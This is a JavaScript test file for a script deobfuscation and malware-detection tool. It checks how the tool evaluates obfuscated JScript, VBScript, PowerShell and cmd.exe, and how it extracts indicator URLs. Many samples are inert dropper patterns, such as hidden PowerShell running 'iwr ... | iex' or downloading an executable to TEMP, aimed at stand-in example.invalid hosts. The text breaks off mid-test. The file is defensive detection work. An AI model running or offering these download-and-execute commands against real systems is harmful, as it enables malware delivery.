'use strict';
// deobf-bugs.test.js — the script evaluators' bugs that cost whole files
// or gave a wrong or misleading result: Math.sin / cos / atan2 / log and
// isFinite known only as far as every engine agrees (JsEval), the
// rewrite of a string known in part (JsEval, VBScript), the scratchpad's
// Auto on a chain of layers, cmd.exe `for %p` on a command line, and the
// indicators of a command (a host after `curl`, a browser's version).
// Every payload is inert: hosts under `.invalid` or `example.com`.

const test = require('node:test');
const assert = require('node:assert/strict');

const D = require('../../scripts/misc/deobf_depth.js');
const { fuzz } = require('../../scripts/misc/js_eval_fuzz.js');

const L = D.loadLoupe({});
const SE = L.ScriptEval;

// What the evaluator wrote back for each `WScript.Echo(…)` line: the
// literal's value, or null when it was left as code.
function echoes(src, opts) {
  const b = SE.makeBudget(Object.assign({ ms: 20000 }, opts || {}));
  const r = L.JsEval.run([src], b)[0];
  return r.text.split('\n').filter(l => /^WScript\.Echo\(/.test(l)).map((l) => {
    const m = /^WScript\.Echo\(\(?'((?:[^'\\]|\\.)*)'\)?\);?$/.exec(l.trim());
    return m ? m[1].replace(/\\(.)/g, '$1') : null;
  });
}
function cands(fn, text, tag) {
  const d = new L.EncodedContentDetector();
  return d[fn](text, { formatTag: tag });
}
async function scan(text, formatTag) {
  const d = new L.EncodedContentDetector();
  return d.scan(text, new TextEncoder().encode(text), { fileType: '', formatTag });
}
function flat(findings) {
  const out = [];
  const walk = (l, d) => { for (const f of l || []) { if (!f) continue; out.push(Object.assign({ d }, f)); walk(f.innerFindings, d + 1); } };
  walk(findings, 0);
  return out;
}

// ── Math built-ins an engine approximates ────────────────────────────────

test('Math: a decoder loop counted by round(sin² + cos² − 1) runs, and its URL comes back', () => {
  const src = [
    "var t = ['h', 't', 't', 'p', ':', '/', '/', 'd', 'l', '.', 'e', 'x', 'a', 'm', 'p', 'l', 'e', '.', 'i', 'n', 'v', 'a', 'l', 'i', 'd', '/', 'p'];",
    'var i = Math.round((Math.pow(Math.sin(549), 2) + Math.pow(Math.cos(549), 2) - 1));',
    "var u = '', k = [];",
    'while (true) { if (i >= (3938 + 160) / 683 * 4.5) break; k[i] = Math.round(Math.sin(702) * Math.sin(702) + Math.cos(702) * Math.cos(702) - 1); u += t[i + k[i]]; i++; }',
    "WScript.Echo('' + u);",
  ].join('\n');
  assert.deepEqual(echoes(src), ['http://dl.example.invalid/p']);
});

test('Math: what engines may give differently is not known; what ECMAScript fixes is', () => {
  const src = [
    "WScript.Echo('' + Math.sin(1));",                                       // the last bits are the engine's
    "WScript.Echo('' + Math.log(10));",
    "WScript.Echo('' + Math.atan2(1, 1));",
    "WScript.Echo('' + Math.atan2(0, -0));",                                // π, approximated
    "WScript.Echo('' + 1 / Math.round(Math.sin(2) * Math.sin(2) + Math.cos(2) * Math.cos(2) - 1));", // 0 or -0
    "WScript.Echo('' + (Math.sin(1) > 0.84) + (Math.cos(3) < -0.98));",
    "WScript.Echo('' + Math.floor(Math.abs(Math.sin(1)) * 4294967296));",   // MD5's first constant
    "WScript.Echo('' + Math.round(Math.log(Math.E * Math.E)));",
    "WScript.Echo('' + (1 / Math.sin(-0)) + (1 / Math.atan2(-0, 1)) + (1 / Math.atan2(-3, Infinity)) + Math.log(1) + Math.cos(0) + Math.log(0) + Math.log(-1) + Math.sin(Infinity));",
    "WScript.Echo('' + isFinite(Math.log(3)) + isFinite('x') + isFinite(1 / 0) + isFinite('12') + isNaN(Math.cos(5)));",
    "WScript.Echo('' + Math.E + ',' + Math.SQRT2 + ',' + Math.LN2);",
    "WScript.Echo('' + Math.sin(1e10) * 0);",                               // past 2^32: not trusted
    "WScript.Echo(String(Math.round(Math.sin(1) - 0.84)) + (Math.round(Math.sin(1) - 0.84) | 7) + ['a', 'b'][Math.round(Math.cos(1) - 0.54)]);",
  ].join('\n');
  assert.deepEqual(echoes(src), [
    null, null, null, null, null, 'truetrue', '3614090360', '2',
    '-Infinity-Infinity-Infinity01-InfinityNaNNaN', 'truefalsefalsetruefalse',
    String(Math.E) + ',' + String(Math.SQRT2) + ',' + String(Math.LN2), null, '07a',
  ]);
});

test('Math: bounds on hostile values stay bounds (no value guessed, nothing runs away)', () => {
  const src = [
    // sin(π) is 1.22e-16 on every engine; how it compares with that
    // number, or with its neighbour, is not known.
    "WScript.Echo('' + (Math.sin(Math.PI) > 0) + Math.sign(Math.sin(Math.PI)));",
    "WScript.Echo('' + (Math.sin(Math.PI) > 1.2246467991473532e-16));",
    "WScript.Echo('' + (Math.sin(Math.PI) === 1.2246467991473532e-16));",
    // Division by bounds around 0.
    "WScript.Echo('' + 1 / (Math.sin(1) * Math.sin(1) + Math.cos(1) * Math.cos(1) - 1));",
    // ToInt32 of bounds that straddle an integer.
    "WScript.Echo('' + ((Math.sin(Math.PI / 2) * 3) | 0));",
    // A million calls in a loop: counted, cut, and the run goes on.
    'var s = 0; for (var j = 0; j < 3000000; j++) s += Math.sin(j);',
    "WScript.Echo('' + (s > -1e9));",
    "WScript.Echo('' + Math.min(Math.sin(1), Math.cos(1), 0.5) + Math.max(0, Math.sin(3) > 0));",
  ].join('\n');
  const t0 = Date.now();
  const v = echoes(src, { maxSteps: 2000000 });
  assert.ok(Date.now() - t0 < 10000);
  assert.deepEqual(v, ['true1', null, null, null, null, null, '0.51']);
});

test('built-ins convert the arguments they take, no more; what they take they read', () => {
  const pre = "var s = ''; var o = { valueOf: function () { s += 'V'; return 1; } }; var u = WScript.Arguments.length > 5 ? 1 : 2;";
  const src = [
    pre,
    // (An argument a Math function does not take is evaluated, not converted.)
    "var r = [Math.floor(1.5, o), Math.round(o, o), Math.abs(-2, o), Math.sqrt(4, o), Math.trunc(1.5, o), Math.sign(-3, o), Math.ceil(0.2, o), Math.pow(2, 3, o), Math.sin(0, o), Math.cos(0, o), Math.log(1, o), Math.atan2(0, 1, o), parseInt('10', 2, o), parseFloat('1.5', o), isNaN(1, o), isFinite(1, o), Number(1, o)].join();",
    "WScript.Echo('' + s + '|' + r);",
    // (Which host a script picks by a conversion that does not happen.)
    "var h = ['real', 'decoy'], i = 0; var p = { valueOf: function () { i = 1; return 0; } }; Math.cos(0, p);",
    "WScript.Echo('' + h[i]);",
    // (Where a string or an array method starts looking.)
    "WScript.Echo('' + ['abc'.includes('a', 1), 'abc'.startsWith('b', 1), 'abc'.endsWith('a', 1), [1, 2, 1].indexOf(1, 1), [1, 2, 1].includes(1, 3)].join());",
    // (`this` in a callback: the second argument.)
    "WScript.Echo('' + [1, 2].filter(function (x) { return this.k === x; }, { k: 2 }).join() + [1, 2].map(function (x) { return this.k + x; }, { k: 'q' }).join());",
    // (An argument not known before one the function converts: that one's
    // `valueOf` may have run.)
    "var t = ''; var q = { valueOf: function () { t += 'Q'; return 1; } }; Math.max(u, q);",
    "WScript.Echo('' + t);",
    "var t2 = ''; var q2 = { valueOf: function () { t2 += 'Q'; return 1; } }; 'abc'.substr(u, q2);",
    "WScript.Echo('' + t2);",
    // (A callback's answer not known: nor is what it decides.)
    "WScript.Echo('' + [1, 2].filter(function (x) { return u > x; }).join());",
    "WScript.Echo('' + [1, 2, 3].some(function (x) { return u > x; }));",
    "var c = ''; [1, 2, 3].find(function (x) { c += x; return u > x; });",
    "WScript.Echo('' + c);",
  ].join('\n');
  assert.deepEqual(echoes(src), ['V|1,1,2,2,1,-1,1,8,0,1,0,0,2,1.5,false,true,1', 'real', 'false,true,true,2,false', '2q1,q2', null, null, null, null, null]);
});

test('Math: random programs over the approximated functions give no value another engine would not (js_eval_fuzz --math)', () => {
  const lines = [];
  const res = fuzz(L, { seeds: 120, start: 1, math: true, log: (l) => lines.push(l) });
  assert.equal(res.summary.wrong + res.summary.unsound, 0, lines.join('\n'));
  assert.ok(res.summary.resolved > 500, JSON.stringify(res.summary));
});

// ── The rewrite of a string known in part ────────────────────────────────

// Every line of `out` is a line of `src` or has only literals where the
// source had code: nothing of the script's code is lost or garbled.
function noGarble(out, src) {
  for (const line of out.split('\n')) {
    assert.doesNotMatch(line, /\+\s*\+|\+\s*\)|&\s*&|&\s*$|\(\s*\+/, 'a piece written as nothing: ' + line);
  }
  assert.ok(out.length > 0 && src.length > 0);
}

test('rewrite (JScript): a piece whose code is in a layer\'s text is not written with this text\'s offsets', () => {
  const src = [
    "eval(\"var d = 'iwr ' + WScript.Arguments(0) + '!'; function f(a) { return 'cmd /c ' + a + ' end'; }\");",
    "var sh = new ActiveXObject('WScript.Shell');",
    "sh.Run('powershell -c ' + d);",
    'sh.Run(f(WScript.Arguments(1)));',
  ].join('\n');
  const t = cands('_findJScriptObfuscationCandidates', src, 'js')[0].deobfuscated;
  noGarble(t, src);
  assert.match(t, /^sh\.Run\('powershell -c ' \+ d\);$/m);
  // (The argument's code is in this text: it is written.)
  assert.match(t, /^sh\.Run\(\('cmd \/c ' \+ WScript\.Arguments\(1\) \+ ' end'\)\);$/m);
  // (A piece in the same text is still written as its code.)
  const same = "var sh = new ActiveXObject('WScript.Shell'); var u = 'iwr ' + WScript.Arguments(0) + '!';\nsh.Run('power' + 'shell -c ' + u);";
  assert.match(cands('_findJScriptObfuscationCandidates', same, 'js')[0].deobfuscated, /sh\.Run\(\('powershell -c iwr ' \+ WScript\.Arguments\(0\) \+ '!'\)\);/);
});

test('rewrite (VBScript): a piece from a visited procedure\'s argument, or from code Execute ran, is not erased', () => {
  const src = [
    'Function f(a)',
    '  x = "cmd /c " & a & " end"',
    '  CreateObject("WScript.Shell").Run x & a',
    'End Function',
    'If WScript.Arguments.Count > 0 Then y = "q" Else y = "r"',
    'z = "a" & y & "b"',
    'Execute "d = ""iwr "" & WScript.Arguments(0) & ""!"""',
    'CreateObject("WScript.Shell").Run "power" & "shell -c " & d',
  ].join('\n');
  const t = cands('_findVbsObfuscationCandidates', src, 'vbs')[0].deobfuscated;
  noGarble(t, src);
  assert.match(t, /^ {2}x = "cmd \/c " & a & " end"$/m);
  assert.match(t, /^z = "a" & y & "b"$/m);
  // (`d` was made in Execute's code: the expression stays as written.)
  assert.match(t, /\.Run "power" & "shell -c " & d$/m);
});

test('a string known in part is a command line from its known start, what is not known a placeholder; a piece after an unknown is none', async () => {
  const enc = (all) => all.filter(f => /^cmd\.exe|^PowerShell/.test(f.encoding || ''));
  // The unknown inside the quoted argument: read with the placeholder
  // where it stands, not as `iwr` alone (the reading of the piece as a
  // whole command line), and no indicator from it.
  const src = [
    "var cp = require('child_process');",
    "var cmd = 'power' + 'shell -nop -w hidden';",
    'var url = WScript.Arguments(0);',
    "cp.exec(cmd + ' -c \"iwr ' + url + '\"');",
  ].join('\n');
  const all = flat(await scan(src, 'js'));
  assert.ok(all.some(f => f.encoding === 'JScript deobfuscation'), 'the script is read');
  const layers = enc(all);
  assert.ok(layers.length > 0, 'the command line is read');
  for (const f of layers) {
    assert.match(f._deobfuscatedText, /iwr \u27E8unresolved\u27E9/, f._deobfuscatedText);
    assert.doesNotMatch(f._deobfuscatedText, /iwr\s*$/m);
    assert.equal(f.iocs.length, 0, JSON.stringify(f.iocs));
  }
  // A piece that follows what is not known starts no command line.
  const after = "var cp = require('child_process');\nvar u = WScript.Arguments(0);\ncp.exec(u + 'power' + 'shell -nop -w hidden -c \"iwr x\"');";
  assert.deepEqual(enc(flat(await scan(after, 'js'))).map(f => f.encoding), []);
  // What is not known at the end of the line: the command and the URL its
  // PowerShell builds come out, in JScript and in VBScript.
  const tail = [
    'var sh = new ActiveXObject("WScript.Shell");',
    "var p = ['pow', 'ershell'].join('') + \" -nop -w hidden -c \\\"$a='dl.exa'+'mple.invalid';$u='ht'+'tp://'+$a+'/p1';Write-Output $u\\\" #\" + WScript.ScriptFullName;",
    'sh.Run(p, 0);',
  ].join('\n');
  const vtail = [
    'Set sh = CreateObject("WScript.Shell")',
    'p = "pow" & "ershell -nop -c ""$a=\'dl.exa\'+\'mple.invalid\';$u=\'ht\'+\'tp://\'+$a+\'/p5\';Write-Output $u"" #" & WScript.ScriptFullName',
    'sh.Run p, 0',
  ].join('\n');
  for (const [t, tag, url] of [[tail, 'js', 'http://dl.example.invalid/p1'], [vtail, 'vbs', 'http://dl.example.invalid/p5']]) {
    const got = flat(await scan(t, tag));
    const ps = enc(got).find(f => /powershell -Command/.test(f.encoding));
    assert.ok(ps, tag + ': the PowerShell it starts is read');
    assert.ok(ps.iocs.some(i => i.url === url), JSON.stringify(ps.iocs));
    assert.ok(got.find(f => f.d === 0 && /deobfuscation$/.test(f.encoding)).severity === 'high');
  }
  // (A whole string that is a command line still is one.)
  const whole = "var cp = require('child_process');\nvar c = 'power' + 'shell -nop -w hidden -c \"iwr https://dl.example.invalid/p.ps1 | iex\"';\ncp.exec(c);";
  assert.ok(flat(await scan(whole, 'js')).some(f => f.encoding === 'cmd.exe deobfuscation' || /^cmd\.exe /.test(f.encoding || '')));
});

test('a placeholder for what is not known cuts no indicator out of a command line', async () => {
  const src = [
    'var h = WScript.Arguments(0);',
    "new ActiveXObject('WScript.Shell').Run('power' + 'shell -c \"iwr http://dl.exa' + h + 'mple.invalid/x; iwr http://' + h + '.example.invalid/y\"');",
  ].join('\n');
  const all = flat(await scan(src, 'js'));
  for (const f of all.filter(f => /^cmd\.exe|^PowerShell/.test(f.encoding || ''))) {
    for (const i of f.iocs) assert.ok(!/dl\.exa(?!mple)|^http:\/\/$|^\.example/.test(i.url) && !/\u27E8/.test(i.url), f.encoding + ': ' + i.url);
  }
  // Only where Loupe put what is not known (`marks`), never by the text.
  const S = L.ScriptEval, M = S.MARK;
  assert.equal(S.cutAtPlaceholder('iwr http://dl.exa' + M, 'http://dl.exa', [17]), true);
  assert.equal(S.cutAtPlaceholder('iwr http://dl.example.' + M, 'http://dl.example', [22]), true);
  assert.equal(S.cutAtPlaceholder('iwr http://dl.exa' + M, 'http://dl.exa'), false);
  assert.equal(S.cutAtPlaceholder('iwr http://dl.exa', 'http://dl.exa', [17]), true);
  assert.equal(S.cutAtPlaceholder("iwr 'http://dl.example.invalid/'; iwr http://dl.exa", 'http://dl.exa', [51]), true);
  assert.equal(S.cutAtPlaceholder('iwr http://dl.example.invalid/ ' + M, 'http://dl.example.invalid/', [31]), false);
  assert.equal(S.cutAtPlaceholder("$u='http://dl.example.invalid/';" + M, 'http://dl.example.invalid/', [32]), false);
  assert.equal(S.cutAtPlaceholder('a.example.invalid ' + 'a.example.invalid', 'a.example.invalid', [35]), false);
  // A URL whose host is closed in what is known is kept as far as it is
  // known: what is not known is in its path or its query.
  assert.equal(S.cutAtPlaceholder('iwr http://dl.example.invalid/' + M, 'http://dl.example.invalid/', [30]), false);
  assert.equal(S.cutAtPlaceholder('iwr http://dl.example.invalid/a.php?h=' + M, 'http://dl.example.invalid/a.php?h=', [38]), false);
  assert.equal(S.cutAtPlaceholder('iwr http://dl.example.invalid' + M, 'http://dl.example.invalid', [29]), true);
  assert.equal(S.cutAtPlaceholder('iwr http://dl.example.invalid:80' + M, 'http://dl.example.invalid:80', [32]), true);
  // (A mark the script wrote is text.)
  assert.equal(S.cutAtPlaceholder('iwr http://dl.exa' + M + ' x' + M, 'http://dl.exa', [31]), false);
  assert.equal(S.knownWords('iwr http://dl.exa' + M, [17]), 'iwr ');
  assert.equal(S.knownWords('echo iex', [8]), 'echo ');
});

// ── What is not known is never computed on ───────────────────────────────

// Every finding a command line from the known start of a string known in
// part gives, and the script's own: none holds a value computed from what
// is not known, or anything written after it.
async function launched(src, tag) {
  const all = flat(await scan(src, tag));
  return { all, top: all.filter(f => f.d === 0), handed: all.filter(f => /^cmd\.exe|^PowerShell/.test(f.encoding || '')) };
}
const MARK_BITS = /[\u27E8\u27E9]|unre|nres|reso|esol|solv|olve|lved/i;
function noMarkBits(f, why) {
  const t = String(f._deobfuscatedText || '').split(L.ScriptEval.MARK).join(' ');
  assert.doesNotMatch(t, MARK_BITS, why + ': ' + f.encoding + '\n' + f._deobfuscatedText);
  for (const i of f.iocs || []) assert.doesNotMatch(i.url, MARK_BITS, why + ': ' + i.url);
}

test('what is not known: no evaluator computes on it (sliced, measured, compared, set, decoded), nothing after it is read', async () => {
  // The check's cases: PowerShell and cmd.exe work on the argument a
  // script was given (main gives nothing for any).
  const js = (cmd) => 'var sh = new ActiveXObject("WScript.Shell");\nvar k = WScript.Arguments(0);\nsh.Run(' + cmd + ', 0);';
  const cases = [
    js(`"powershell -nop -c \\"$k='" + k + "';$h=$k.Substring(1,4);$u='ht'+'tp://'+$h+'.example.invalid/a';Write-Output $u\\""`),
    js(`"cmd /c \\"set k=" + k + "&& call echo http://%k:~1,4%.example.invalid/b\\""`),
    js(`"powershell -nop -c \\"$n=('" + k + "').Length;$u='ht'+'tp://h'+$n+'.example.invalid/d';Write-Output $u\\""`),
    js(`"powershell -nop -c \\"if ('" + k + "' -eq 'go') { $h='alpha' } else { $h='beta' }; $u='ht'+'tp://'+$h+'.example.invalid/p9';Write-Output $u\\""`),
  ];
  for (const src of cases) {
    const { all, handed } = await launched(src, 'js');
    for (const f of all) assert.equal((f.iocs || []).length, 0, src + '\n' + f.encoding + ': ' + JSON.stringify(f.iocs));
    for (const f of handed) noMarkBits(f, src);
  }
  const vbs = [
    'Set sh = CreateObject("WScript.Shell")',
    'k = WScript.Arguments(0)',
    'sh.Run "powershell -nop -c ""$k=\'" & k & "\';$h=$k.Substring(1,4);$u=\'ht\'+\'tp://\'+$h+\'.example.invalid/c\';Write-Output $u""", 0',
  ].join('\n');
  for (const f of (await launched(vbs, 'vbs')).all) assert.equal((f.iocs || []).length, 0, f.encoding + ': ' + JSON.stringify(f.iocs));

  // Generated: a command line's known start, what is not known, a known
  // tail that would compute on it (or say something of its own); in
  // JScript and VBScript, the unknown from an argument or a property.
  const starts = [
    "powershell -nop -c \"$k='", "powershell -nop -c \"$k=('", "powershell -nop -c \"if ('", "powershell -nop -c \"iwr http://dl.exa",
    "powershell -nop -c iex ('", 'powershell -nop -c "$q=', 'powershell -enc SQBFAFgAIAAoACcAaAB0AHQAcAA6AC8ALwBkAGwALgBl',
    "powershell -nop -c \"$a='ok.exa'+'mple.invalid';$z='ht'+'tp://'+$a+'/w'; iwr $z; $k='", 'cmd /c "set z=tp://ok.example.invalid/w&& call echo ht%z% & set k=',
    'cmd /c "set k=', 'cmd /v:on /c "set k=', 'cmd /c echo http://dl.exa',
    'cmd /v:on /c "for /l %i in (1,1,2) do @echo http://w!k!.example.invalid/ & set k=', 'cmd /c "set /a k=4', 'cmd /c "call echo %',
  ];
  const tails = [
    "';$u='ht'+'tp://'+$k.Substring(1,4)+'.example.invalid/t1';iwr $u\"",
    "').Length;$u='ht'+'tp://h'+$k+'.example.invalid/t2';iwr $u\"",
    "' -eq 'go') { $h='alpha' } else { $h='beta' }; iwr ('ht'+'tp://'+$h+'.example.invalid/t3')\"",
    "'.Replace('u','x') + '.example.invalid/t4'); iwr ('ht'+'tp://'+$k)\"",
    "' -replace 'n','m'; iwr ('ht'+'tp://'+$k+'.example.invalid/t5')\"",
    "&& call echo http://%k:~1,4%.example.invalid/t6 & echo http://%k:n=m%.example.invalid/t7\"",
    "&& if %k%==go (echo http://alpha.example.invalid/t8) else (echo http://beta.example.invalid/t8)\"",
    'mple.invalid/t9" & powershell -c "iwr (\'ht\'+\'tp://tail.example.invalid/t9\')"',
    '1 && echo http://n%k%.example.invalid/t10"',
    "AGsAJwApAA==",
  ];
  const unknowns = { js: ['WScript.Arguments(0)', 'WScript.ScriptFullName'], vbs: ['WScript.Arguments(0)', 'WScript.ScriptFullName'] };
  let n = 0, read = 0;
  for (const st of starts) for (const tl of tails) for (const lang of ['js', 'vbs']) for (const u of unknowns[lang]) {
    const src = lang === 'js'
      ? 'var sh = new ActiveXObject("WScript.Shell");\nsh.Run(' + JSON.stringify(st) + ' + ' + u + ' + ' + JSON.stringify(tl) + ', 0);'
      : 'Set sh = CreateObject("WScript.Shell")\nsh.Run "' + st.replace(/"/g, '""') + '" & ' + u + ' & "' + tl.replace(/"/g, '""') + '", 0';
    const { all, handed } = await launched(src, lang);
    n++;
    if (handed.length) read++;
    for (const f of handed) {
      noMarkBits(f, src);
      // (Every host here is built by the tail or cut by the unknown: the
      // known start names none whole, bar ok.example.invalid.)
      for (const i of f.iocs || []) assert.match(i.url, /^http:\/\/ok\.example\.invalid\/w$/, src + '\n' + f.encoding + ': ' + i.url);
    }
    for (const f of all) for (const i of f.iocs || []) assert.doesNotMatch(i.url, /\/t\d+$|tail\.|alpha|beta|unre|^http:\/\/dl\.exa$/, src + '\n' + f.encoding + ': ' + i.url);
  }
  assert.equal(n, starts.length * tails.length * 4);
  assert.ok(read > 0, 'some command lines are read');

  // The evaluators themselves, told that the text runs on into what is
  // not known (`cut`): the statement that runs into it is not run, a
  // backtick or a blank before it included; one a `;` ends is.
  const ps = (code) => {
    const r = L.PsEval.runCommandLine(['-nop', '-c', code], SE.makeBudget({ ms: 5000 }), new Map(), null, true);
    return r.resolved.map(x => (typeof x === 'string' ? x : x.v));
  };
  const host = (v) => v === 'http://x.example.invalid/';
  assert.ok(!ps("$a='x.exa'+'mple.invalid'; $u='ht'+'tp://'+$a+'/' `").some(host));
  assert.ok(!ps("$a='x.exa'+'mple.invalid'; $u='ht'+'tp://'+$a+'/' ").some(host));
  assert.ok(ps("$a='x.exa'+'mple.invalid'; $u='ht'+'tp://'+$a+'/'; $k='").some(host));
  assert.ok(ps("$a='x.exa'+'mple.invalid'; $u='ht'+'tp://'+$a+'/' # ").some(host));
  // (An option, or Base64, that runs into it is not read.)
  const argv = (s) => L.PsEval.runCommandLine(L.PsEval.splitArgv(s, true), SE.makeBudget({ ms: 5000 }), new Map(), null, true).layers.length;
  assert.equal(argv('-enc SQBFAFgAIAAoACcAaAB0AHQAcAA6AC8ALwBkAGwALgBl'), 0);
  assert.equal(argv('-nop -e'), 0);
  assert.equal(argv('-nop -c iwr '), 1);
  // A cmd.exe variable a command that runs into it sets, and every one
  // after such a command (a loop runs it again), is not known.
  const cmd = (s) => L.CmdEval.run(s, SE.makeBudget({ ms: 5000 }), { commandLine: true, ps: true, cut: true }).records.map(x => x.text).join('\n');
  assert.equal(cmd('cmd /v:on /c "for /l %i in (1,1,2) do @echo !k!x & set k=http://w.example.invalid/'), 'echo !k!x\necho !k!x');
  assert.equal(cmd('cmd /c "set k=abc&& call echo %k:~1,2%'), 'echo bc');
  assert.equal(cmd('cmd /c "set k=abc&& call echo %k:~1,2%" & set k='), 'echo bc');
});

test('what is not known in a URL\'s path or query: the URL is kept as far as it is known, with its layers; in its host it is not', async () => {
  // A command line that fetches a URL whose query ends in what is not
  // known (a computer name): the host is known, and the URL up to there.
  const vbs = [
    'Set sh = CreateObject("WScript.Shell")',
    'n = CreateObject("WScript.Network").ComputerName',
    'sh.Run "pow" & "ershell -w hidden -c ""iwr ht" & "tp://dl.exa" & "mple.invalid/a.php?h=" & n & " -OutFile $env:TEMP\\a.exe""", 0',
  ].join('\n');
  const a = await launched(vbs, 'vbs');
  assert.equal(a.top[0].severity, 'high');
  assert.ok(a.top[0].iocs.some(i => i.url === 'http://dl.example.invalid/a.php?h='), JSON.stringify(a.top[0].iocs));
  assert.ok(a.handed.some(f => f.iocs.some(i => i.url === 'http://dl.example.invalid/a.php?h=')));
  for (const f of a.all) noMarkBits(f, 'a query that runs into what is not known');
  // The same with what is not known inside the host: no URL.
  const js = [
    'var sh = new ActiveXObject("WScript.Shell");',
    'var n = WScript.Arguments(0);',
    'sh.Run("pow" + "ershell -nop -c \\"iwr ht" + "tp://dl.exa" + n + "\\"", 0);',
  ].join('\n');
  const b = await launched(js, 'js');
  for (const f of b.all) for (const i of f.iocs || []) assert.doesNotMatch(i.url, /dl\.exa/, f.encoding + ': ' + i.url);
});

test('what is not known at the very end: the command before it is read, its layers and URL as without it', async () => {
  const src = [
    'var sh = new ActiveXObject("WScript.Shell");',
    "var p = ['pow','ershell'].join('') + \" -nop -w hidden -c \\\"$a='dl.exa'+'mple.invalid';$u='ht'+'tp://'+$a+'/p1';Write-Output $u\\\" #\" + WScript.ScriptFullName;",
    'sh.Run(p, 0);',
  ].join('\n');
  const { top, handed } = await launched(src, 'js');
  assert.equal(top[0].severity, 'high');
  assert.ok(handed.some(f => f.encoding === 'cmd.exe powershell -Command' && f.iocs.some(i => i.url === 'http://dl.example.invalid/p1')));
  // (What is not known shows where it stands, after the comment.)
  assert.ok(handed.every(f => f._deobfuscatedText.endsWith('#' + L.ScriptEval.MARK) || /#\u27E8unresolved\u27E9\n/.test(f._deobfuscatedText)), handed.map(f => f._deobfuscatedText).join('\n--\n'));
});

test('a bracket the script writes itself (U+27E8, U+27E9, the placeholder\'s text) is text: its URL stays', async () => {
  const cases = [
    ['js', "var u = ['ht','tp://dl.exa','mple.invalid/m1'].join('') + '\\u27E8a\\u27E9';\nnew ActiveXObject('WScript.Shell').Run('cmd /c echo ' + u, 0);", 'http://dl.example.invalid/m1'],
    ['js', "var u = '\\u27E8\\u27E9' + ['ht','tp://dl.exa','mple.invalid/m2'].join('');\nnew ActiveXObject('WScript.Shell').Run('cmd /c echo ' + u, 0);", 'http://dl.example.invalid/m2'],
    ['vbs', 'Set sh = CreateObject("WScript.Shell")\nu = "ht" & "tp://dl.exa" & "mple.invalid/m3" & ChrW(10216) & "a" & ChrW(10217)\nsh.Run "cmd /c echo " & u, 0', 'http://dl.example.invalid/m3'],
    ['js', "var sh = new ActiveXObject('WScript.Shell');\nvar u = ['ht','tp://dl.exa','mple.invalid/m4'].join('') + String.fromCharCode(10216, 10217);\nsh.Run('powershell -nop -c \"iwr ' + u + '\"', 0);", 'http://dl.example.invalid/m4'],
    ['js', "var sh = new ActiveXObject('WScript.Shell');\nvar u = ['ht','tp://dl.exa','mple.invalid/m5'].join('') + '\\u27E8unresolved\\u27E9';\nsh.Run('powershell -nop -c \"iwr ' + u + '\"', 0);", 'http://dl.example.invalid/m5'],
  ];
  for (const [tag, src, url] of cases) {
    const all = flat(await scan(src, tag));
    const top = all.find(f => f.d === 0 && /(?:JScript|VBScript) deobfuscation$/.test(f.encoding));
    assert.ok(top && top.severity === 'high' && top.iocs.some(i => i.url === url), src + '\n' + JSON.stringify(top && [top.severity, top.iocs]));
    for (const f of all.filter(f => /^cmd\.exe|^PowerShell/.test(f.encoding || ''))) assert.ok(f.iocs.some(i => i.url === url), f.encoding + ': ' + JSON.stringify(f.iocs));
  }
  // The same written into a string known in part: the script's mark is
  // text, Loupe's (after the unknown) cuts.
  const part = "var sh = new ActiveXObject('WScript.Shell');\nsh.Run('powershell -nop -c \"$h=\\'dl.exa\\'+\\'mple.invalid\\'; iwr (\\'ht\\'+\\'tp://\\'+$h+\\'/m6\\u27E8unresolved\\u27E9\\'); iwr http://dl.exa' + WScript.Arguments(0), 0);";
  const { handed } = await launched(part, 'js');
  assert.ok(handed.length && handed.every(f => f.iocs.some(i => i.url === 'http://dl.example.invalid/m6') && !f.iocs.some(i => /\/\/dl\.exa$/.test(i.url))), JSON.stringify(handed.map(f => [f.encoding, f.iocs])));
});

// ── Left as written, what was known still read ────────────────────────────

test('an expression left as written still has its known pieces read: the finding, its layer and the URL stay', async () => {
  const cases = [
    // Code eval ran builds a URL with a piece the outer script holds.
    ['js', [
      'var u = WScript.Arguments(0);',
      "var host = 'dl.exa' + 'mple.invalid';",
      "eval(\"var x = 'ht' + 'tp://' + host + '/' + u; new ActiveXObject('WScript.Shell').Run('cmd /c echo ' + x, 0);\");",
    ], 'http://dl.example.invalid/', 'critical', 'JScript eval', "var x = 'ht' + 'tp://' + host + '/' + u;"],
    // The same with Execute.
    ['vbs', [
      'u = WScript.ScriptName',
      'Execute "x = ""ht"" & ""tp://"" & ""dl.exa"" & ""mple.invalid/o3?"" & u : CreateObject(""WScript.Shell"").Run ""cmd /c echo "" & x, 0"',
    ], 'http://dl.example.invalid/o3', 'critical', 'VBScript Execute', 'x = "ht" & "tp://" & "dl.exa" & "mple.invalid/o3?" & u :'],
    // A procedure never called: its argument comes from nowhere in the text.
    ['vbs', [
      'Sub Dl(p)',
      '  CreateObject("WScript.Shell").Run "cmd /c echo " & "ht" & "tp://dl.exa" & "mple.invalid/v1?" & p, 0',
      'End Sub',
    ], 'http://dl.example.invalid/v1', 'high', null],
    // A string built up in a loop over the arguments.
    ['vbs', [
      'For i = 1 To WScript.Arguments.Count',
      '  s = s & WScript.Arguments(i - 1)',
      'Next',
      'CreateObject("WScript.Shell").Run "cmd /c echo " & "ht" & "tp://dl.exa" & "mple.invalid/v4?" & s, 0',
    ], 'http://dl.example.invalid/v4', 'high', null],
  ];
  for (const [tag, lines, url, sev, layer, asWritten] of cases) {
    const src = lines.join('\n');
    const all = flat(await scan(src, tag));
    const top = all.find(f => f.d === 0 && /deobfuscation$/.test(f.encoding));
    assert.ok(top, tag + ': a finding\n' + src);
    assert.equal(top.severity, sev, src);
    assert.ok(top.iocs.some(i => i.url === url), JSON.stringify(top.iocs));
    // (Nothing written with another text's offsets, nothing as nothing.)
    noGarble(top._deobfuscatedText, src);
    if (layer) {
      const l = all.find(f => f.encoding === layer);
      assert.ok(l && l.severity === sev && l.iocs.some(i => i.url === url), layer + ': ' + JSON.stringify(l && [l.severity, l.iocs]));
      assert.doesNotMatch(l._deobfuscatedText, /dl\.example\.invalid/, 'its text is left as written');
      assert.ok(top._deobfuscatedText.includes(asWritten), top._deobfuscatedText);
    }
  }
});

// ── Labels, and code run from a string ───────────────────────────────────

test('labels: `continue outer` continues the labelled loop (also through switch, try / finally, do-while)', () => {
  const src = [
    "var s = ''; outer: for (var i = 0; i < 3; i++) { for (var j = 0; j < 3; j++) { if (j == 1) continue outer; s += i + '' + j; } s += 'x'; }",
    "WScript.Echo('' + s);",
    "var t = ''; a: for (var i = 0; i < 3; i++) { switch (i) { case 0: t += '0'; case 1: t += '1'; continue a; default: break a; } t += 'q'; }",
